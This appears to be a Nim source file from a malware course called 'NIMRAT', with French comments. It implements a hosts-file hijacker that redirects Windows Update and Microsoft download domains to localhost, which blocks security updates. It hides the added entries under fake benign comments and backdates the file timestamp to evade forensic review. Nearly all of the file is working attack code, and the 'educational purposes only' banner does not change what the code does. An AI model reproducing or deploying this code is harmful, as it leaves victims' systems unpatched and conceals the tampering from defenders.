# ============================================================================
# MODULE 2 : HOSTS FILE HIJACKER
# ============================================================================
# Description : Modification du fichier hosts pour bloquer des sites
# Difficulté  : ⭐⭐ Intermédiaire
# Prérequis   : Droits administrateur REQUIS
# Technique   : MITRE ATT&CK T1565.001 (Stored Data Manipulation)
# ============================================================================

import os, times, random, strutils

randomize()

# ----------------------------------------------------------------------------
# CONSTANTES
# ----------------------------------------------------------------------------
const HOSTS_PATH = r"C:\Windows\System32\drivers\etc\hosts"

# Sites à bloquer (exemple : mises à jour Windows/AV)
const BLOCKED_SITES = [
  "windowsupdate.microsoft.com",
  "update.microsoft.com",
  "download.windowsupdate.com",
  "ntservicepack.microsoft.com",
  "windowsupdate.com",
  "download.microsoft.com"
]

# Commentaires légitimes pour camoufler
const FAKE_COMMENTS = [
  "# Network optimization settings",
  "# Enhanced DNS resolution",
  "# Performance tuning entries",
  "# Local network aliases",
  "# Development environment hosts"
]

# ----------------------------------------------------------------------------
# FONCTION : Vérifier droits admin
# ----------------------------------------------------------------------------
proc isAdmin(): bool =
  when defined(windows):
    try:
      let testFile = r"C:\Windows\System32\test_admin.tmp"
      writeFile(testFile, "test")
      removeFile(testFile)
      return true
    except:
      return false
  else:
    return false

# ----------------------------------------------------------------------------
# FONCTION : Ajouter commentaire aléatoire
# ----------------------------------------------------------------------------
proc getRandomComment(): string =
  return FAKE_COMMENTS[rand(FAKE_COMMENTS.len - 1)] & "\n"

# ----------------------------------------------------------------------------
# FONCTION : Hijacker le fichier hosts
# ----------------------------------------------------------------------------
proc hijackHosts(): bool =
  if not isAdmin():
    echo "[-] Administrator rights required!"
    return false
  
  try:
    # Lire le contenu actuel
    let original = readFile(HOSTS_PATH)
    
    # Vérifier si déjà modifié
    if BLOCKED_SITES[0] in original.toLower():
      echo "[*] Hosts file already hijacked"
      return true
    
    # Créer backup
    let backupPath = HOSTS_PATH & ".backup"
    writeFile(backupPath, original)
    echo "[+] Backup created: ", backupPath
    
    # Préparer les entrées malveillantes
    var malicious = "\n\n" & getRandomComment()
    
    for site in BLOCKED_SITES:
      malicious &= "127.0.0.1  " & site & "\n"
      sleep(rand(50..200))  # Délai aléatoire
    
    # Écrire le nouveau fichier
    writeFile(HOSTS_PATH, original & malicious)
    echo "[+] Hosts file hijacked successfully"
    
    # Anti-forensics : modifier la date
    let oldTime = getTime() - initDuration(days = 30)
    setLastModificationTime(HOSTS_PATH, oldTime)
    echo "[+] File timestamp backdated (anti-forensics)"
    
    return true
    
  except Exception as e:
    echo "[-] Error: ", e.msg
    return false

# ----------------------------------------------------------------------------
# FONCTION : Restaurer le fichier hosts
# ----------------------------------------------------------------------------
proc restoreHosts(): bool =
  if not isAdmin():
    echo "[-] Administrator rights required!"
    return false
  
  try:
    let backupPath = HOSTS_PATH & ".backup"
    
    if not fileExists(backupPath):
      echo "[-] Backup not found"
      return false
    
    # Restaurer depuis le backup
    let backup = readFile(backupPath)
    writeFile(HOSTS_PATH, backup)
    
    # Supprimer le backup
    removeFile(backupPath)
    
    echo "[+] Hosts file restored"
    return true
    
  except Exception as e:
    echo "[-] Error: ", e.msg
    return false

# ----------------------------------------------------------------------------
# FONCTION : Afficher le contenu du hosts
# ----------------------------------------------------------------------------
proc displayHosts() =
  try:
    let content = readFile(HOSTS_PATH)
    echo "\n" & "=" .repeat(60)
    echo "HOSTS FILE CONTENT:"
    echo "=" .repeat(60)
    echo content
    echo "=" .repeat(60) & "\n"
  except Exception as e:
    echo "[-] Error reading hosts: ", e.msg

# ============================================================================
# MAIN
# ============================================================================
when isMainModule:
  echo "\n" & "=" .repeat(60)
  echo "  NIMRAT - Hosts File Hijacker"
  echo "  Educational purposes only - v1.0"
  echo "=" .repeat(60) & "\n"
  
  # Menu
  echo "Options:"
  echo "  1) Hijack hosts file"
  echo "  2) Restore hosts file"
  echo "  3) Display hosts file"
  echo "  4) Exit"
  echo ""
  
  stdout.write("Choose option [1-4]: ")
  let choice = readLine(stdin)
  
  case choice
  of "1":
    echo "\n[*] Hijacking hosts file..."
    if hijackHosts():
      echo "\n[+] Operation successful!"
      echo "[*] Blocked sites:"
      for site in BLOCKED_SITES:
        echo "    - ", site
    else:
      echo "\n[-] Operation failed"
  
  of "2":
    echo "\n[*] Restoring hosts file..."
    if restoreHosts():
      echo "\n[+] Restoration successful!"
    else:
      echo "\n[-] Restoration failed"
  
  of "3":
    displayHosts()
  
  of "4":
    echo "\n[*] Exiting..."
  
  else:
    echo "\n[-] Invalid choice"
  
  echo ""
